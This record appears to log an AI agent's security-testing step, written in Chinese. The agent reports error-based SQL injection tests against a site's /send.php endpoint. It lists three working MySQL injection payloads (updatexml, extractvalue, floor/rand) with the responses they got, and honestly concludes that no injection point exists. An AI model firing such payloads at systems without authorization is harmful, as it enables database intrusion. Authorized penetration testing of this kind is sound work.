# Action Call Record

## Action

- Name: output_evidence
- Human Readable Thought: 

## Params

```json
{"@action":"output_evidence","evidence":"## 报错注入验证结果（1-2-1）\n\n### 测试执行\n对 /send.php（唯一 PHP 动态端点）POST 提交 3 种 MySQL 报错注入 payload：\n\n1. **updatexml**: `name=test' AND updatexml(1,concat(0x7e,(SELECT version())),1)-- -` → 302, Content-Length: 18555, 无 SQL 错误\n2. **extractvalue**: `name=test' AND extractvalue(1,concat(0x7e,(SELECT version())))-- -` → 302, Content-Length: 18555, 无 SQL 错误\n3. **floor/rand/group by**: `name=test' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT version()),FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- -` → 302, Content-Length: 18555, 无 SQL 错误\n\n### 判定\n- 验证标准「连续3种报错payload均无回显则判定失败」已满足\n- 根因：/send.php 不存在 SQL 注入点（输入未到达 SQL 执行层），报错注入不可用\n- 前提修正：任务假设「已确认的注入参数」不成立，所有已知端点均无注入点","identifier":"error_based_sqli_negative","next_movements":[{"id":"error_based_result","op":"done"}],"server_name":""}
```

